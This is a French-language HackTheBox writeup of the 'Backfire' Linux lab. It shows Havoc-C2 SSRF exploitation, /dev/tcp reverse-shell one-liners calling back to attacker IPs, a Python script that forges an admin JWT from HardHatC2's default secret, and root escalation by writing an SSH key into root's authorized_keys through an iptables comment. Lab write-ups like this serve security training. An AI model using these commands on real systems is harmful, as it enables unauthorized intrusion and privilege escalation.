---
description: >-
  Backfire HackTheBox Medium Linux machine writeup covering information leakage (Yaotl file), Havoc-C2 exploitation (Port 40046), SSH Key Creation, and Pivoting (User: Sergej), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Backfire HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/643" %}

{% hint style="warning" %}
**Skills:**

* Information Leakage (Yaotl file)
* Havoc-C2 Exploitation (Port 40046)
* SSH Key Creation
* Pivoting (User: Sergej)
* HardHat Exploitation (Port 7096)
  * HardHat - Bypass Authentication
  * HardHat - Remote Code Execution
* Sudo Privilege Escalation (IPTables)
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2802).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2803).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.11.49 -oN allPorts
```

<figure><img src="../../../.gitbook/assets/image (2804).png" alt=""><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap: (22,443,8000)

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,443,8000 10.10.11.49 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2805).png" alt=""><figcaption></figcaption></figure>

### Port 8000

Sur le port 8000, nous trouvons deux fichiers intéressants :

* `disable_tls.path`
* `havoc.yaotl`

<figure><img src="../../../.gitbook/assets/image (2806).png" alt=""><figcaption></figcaption></figure>

Le fichier **havoc.yaotl** contient deux utilisateurs avec leurs mots de passe ainsi qu'un nom de domaine :

* **ilya:** `CobaltStr1keSuckz!`
* **sergej:** `1w4nt2sw1tch2h4rdh4tc2`
* **Host:** `backfire.htb`

<figure><img src="../../../.gitbook/assets/image (2807).png" alt=""><figcaption></figcaption></figure>

Nous ajoutons ce nom d'hôte dans notre fichier `/etc/hosts` pour faciliter l'accès.

<figure><img src="../../../.gitbook/assets/image (2808).png" alt="" width="563"><figcaption></figcaption></figure>

Le fichier **disable\_tls.path** contient un patch pour désactiver TLS sur le port de gestion WebSocket (40056) dans Havoc. Ce patch remplace "wss://" par "ws://" et retire la configuration SSL pour le client et le serveur. L'auteur justifie ce changement en précisant que ce port n'accepte que les connexions locales via SSH forwarding, réduisant ainsi les risques de sécurité. Ce patch semble également être une ironie sur le manque de travail de l'utilisateur **sergej**.

<figure><img src="../../../.gitbook/assets/image (2809).png" alt=""><figcaption></figcaption></figure>

## Port 40046 Havoc-C2

{% embed url="https://github.com/thisisveryfunny/CVE-2024-41570-Havoc-C2-RCE" %}

Pour exploiter la vulnérabilité SSRF dans Havoc, nous créons un fichier `payload.sh` contenant le code suivant :

```bash
#!/bin/bash
 
bash -i >& /dev/tcp/10.10.14.254/4444 0>&1
```

Ensuite, nous mettons en place un serveur web pour héberger notre payload avec la commande suivante :

```bash
python3 -m http.server 80
```

Nous écoutons ensuite sur le port 4444 avec netcat pour recevoir la connexion inversée :

```bash
nc -nlvp 4444
```

Nous modifions le script pour y inclure les informations pertinentes, puis exécutons l'exploitation via la commande suivante :

<figure><img src="../../../.gitbook/assets/image (2811).png" alt=""><figcaption></figcaption></figure>

```bash
python3 exploit.py -t https://backfire.htb -i 127.0.0.1 -p 40056
```

**Accès utilisateur :**

L'utilisateur **ilya** permet de se connecter à la machine cible.

<figure><img src="../../../.gitbook/assets/image (2810).png" alt=""><figcaption></figcaption></figure>

#### Traitement de la terminal

<pre class="language-bash"><code class="lang-bash">script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
<strong>export SHELL=bash
</strong>stty rows 44 columns 184
</code></pre>

### Flag user.txt

<figure><img src="../../../.gitbook/assets/{AE475101-4396-469A-BA85-F8A3B0B55636}.png" alt="" width="563"><figcaption></figcaption></figure>

Nous observons qu'une tâche cron expulse notre session toutes les 2 minutes. Pour contourner ce problème, nous allons créer des clés SSH.

### **Création de clés SSH :**

Nous générons une nouvelle clé SSH en utilisant la commande suivante :

{% code overflow="wrap" %}
```bash
ssh-keygen -t rsa -b 4096 -f ~/.ssh/id_rsa
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{AA9D8671-4A32-4556-A9F3-3289AB78EC50}.png" alt=""><figcaption></figcaption></figure>

Nous modifions ensuite le fichier `authorized_keys` pour y ajouter notre clé publique :

{% code overflow="wrap" %}
```bash
echo "YOU KEY" | tee -a ~/.ssh/authorized_keys
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (761).png" alt=""><figcaption></figcaption></figure>

Nous nous connectons ensuite à la machine cible en utilisant SSH :

```bash
ssh ilya@backfire.htb
```

<figure><img src="../../../.gitbook/assets/image (762).png" alt=""><figcaption></figcaption></figure>

### **Pivoting utilisateur Sergej :**

Dans le répertoire de l'utilisateur `ilya`, nous trouvons un fichier `hardhat.txt` contenant le message suivant :

> Sergej a dit qu'il avait installé HardHatC2 pour effectuer des tests et n'avait pas modifié les paramètres par défaut. J'espère qu'il préfère Havoc car je ne veux pas apprendre un autre framework C2, et Go

<figure><img src="../../../.gitbook/assets/image (763).png" alt=""><figcaption></figcaption></figure>

Nous examinons les ports internes avec la commande `netstat` :

```bash
netstat -tuln
```

Les ports 5000 et 7096 semblent particulièrement intéressants.

<figure><img src="../../../.gitbook/assets/image (764).png" alt=""><figcaption></figcaption></figure>

**Port forwarding :**

Nous effectuons un port forwarding avec SSH pour accéder aux services internes :

```bash
ssh -L 5000:127.0.0.1:5000 -L 7096:127.0.0.1:7096 ilya@backfire.htb
```

## **Port 7096 - HardHatC2 CMS :**

Sur le port 7096, nous trouvons le CMS HardHat.

<figure><img src="../../../.gitbook/assets/{CAF9B213-D2BF-438F-920E-62388C3679DA}.png" alt=""><figcaption></figcaption></figure>

### **Bypass d'authentification HardHat C2 :**

{% embed url="https://blog.sth.sh/hardhatc2-0-days-rce-authn-bypass-96ba683d9dd7" %}

Nous utilisons le script suivant pour contourner l'authentification et créer un nouvel utilisateur :

```python
import jwt  
import datetime  
import uuid  
import requests  
  
rhost = '127.0.0.1:5000'  
  
# Craft Admin JWT  
secret = "jtee43gt-6543-2iur-9422-83r5w27hgzaq"  
issuer = "hardhatc2.com"  
now = datetime.datetime.utcnow()  
  
expiration = now + datetime.timedelta(days=28)  
payload = {  
"sub": "HardHat_Admin",  
"jti": str(uuid.uuid4()),  
"http://schemas.xmlsoap.org/ws/2005/05/identity/claims/nameidentifier": "1",  
"iss": issuer,  
"aud": issuer,  
"iat": int(now.timestamp()),  
"exp": int(expiration.timestamp()),  
"http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "Administrator"  
}  
  
token = jwt.encode(payload, secret, algorithm="HS256")  
print("Generated JWT:")  
print(token)  
  
# Use Admin JWT to create a new user 'sth_pentest' as TeamLead  
burp0_url = f"https://{rhost}/Login/Register"  
burp0_headers = {  
"Authorization": f"Bearer {token}",  
"Content-Type": "application/json"  
}  
burp0_json = {  
"password": "jordan12345",  
"role": "TeamLead",  
"username": "jordan"  
}  
r = requests.post(burp0_url, headers=burp0_headers, json=burp0_json, verify=False)  
print(r.text)
```

Le script génère l'utilisateur `jordan` avec le rôle `TeamLead`.

<figure><img src="../../../.gitbook/assets/image (766).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{E9238EDA-497D-4012-8749-D86F6DDA1C96}.png" alt=""><figcaption></figcaption></figure>

### Hardhat C2 (RCE)

Sur la partie `ImplantInteract`, nous avons accès à un terminal. En exécutant la commande `whoami`, nous voyons que nous sommes connectés en tant qu'utilisateur `sergej`.

<figure><img src="../../../.gitbook/assets/image (767).png" alt=""><figcaption></figcaption></figure>

Nous établissons une reverse shell pour l'utilisateur `sergej` en écoutant sur le port 443 :

```bash
nc -nlvp 443
```

Et exécutons la commande suivante pour établir la connexion inversée

```bash
bash -c "bash -i >& /dev/tcp/10.10.14.163/443 0>&1"
```

Une fois connecté, nous ajoutons notre clé SSH à `authorized_keys` pour pouvoir nous reconnecter Easyment :

<figure><img src="../../../.gitbook/assets/{5CF0CBAF-AF14-482B-B5CD-78B0329A1283}.png" alt="" width="563"><figcaption></figcaption></figure>

```bash
echo "your key" | tee -a ~/.ssh/authorized_keys
```

## **Privilege Escalation :**

### **Sudo - IP-Tables**

**Vérification des droits sudo**

Nous commençons par vérifier les droits sudo disponibles sur la machine :

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/{17667C7C-F156-4A91-BD54-F52F5758E629}.png" alt="" width="556"><figcaption></figcaption></figure>

Nous découvrons que l'utilisateur dispose des droits `sudo` sans mot de passe pour les commandes suivantes :

* `/usr/sbin/iptables`
* `/usr/sbin/iptables-save`

**Génération d’une paire de clés SSH**

Nous générons une paire de clés SSH pour injecter notre clé publique dans les fichiers d'authentification de root :

```bash
ssh-keygen  -t ed25519
```

Voici la clé publique générée :

{% code overflow="wrap" %}
```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAcikYtchlCaD+kDGQOFivZDZ27BZ4QodyiLhBAkTgNl jordan@parrot
```
{% endcode %}

**Injection de la clé publique dans iptables**

Nous utilisons le champ `--comment` d’`iptables` pour injecter notre clé publique dans une règle

{% code overflow="wrap" %}
```bash
sudo /usr/sbin/iptables -A INPUT -i lo -j ACCEPT -m comment --comment $'\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAcikYtchlCaD+kDGQOFivZDZ27BZ4QodyiLhBAkTgNl jordan@parrot\n'
```
{% endcode %}

Nous vérifions que la règle a bien été ajoutée :

```bash
 sudo /usr/sbin/iptables -L
```

<figure><img src="../../../.gitbook/assets/image (439).png" alt=""><figcaption></figcaption></figure>

**Sauvegarde dans le fichier authorized\_keys**

Nous sauvegardons les règles iptables dans un fichier qui sera utilisé comme fichier `authorized_keys` de l'utilisateur root :

```bash
sudo /usr/sbin/iptables-save -f /root/.ssh/authorized_keys2
```

**Connexion en tant que root**

Enfin, nous pouvons nous connecter en SSH en tant que root :

```bash
ssh root@backfire.htb
```

<figure><img src="../../../.gitbook/assets/image (440).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (441).png" alt="" width="516"><figcaption></figcaption></figure>
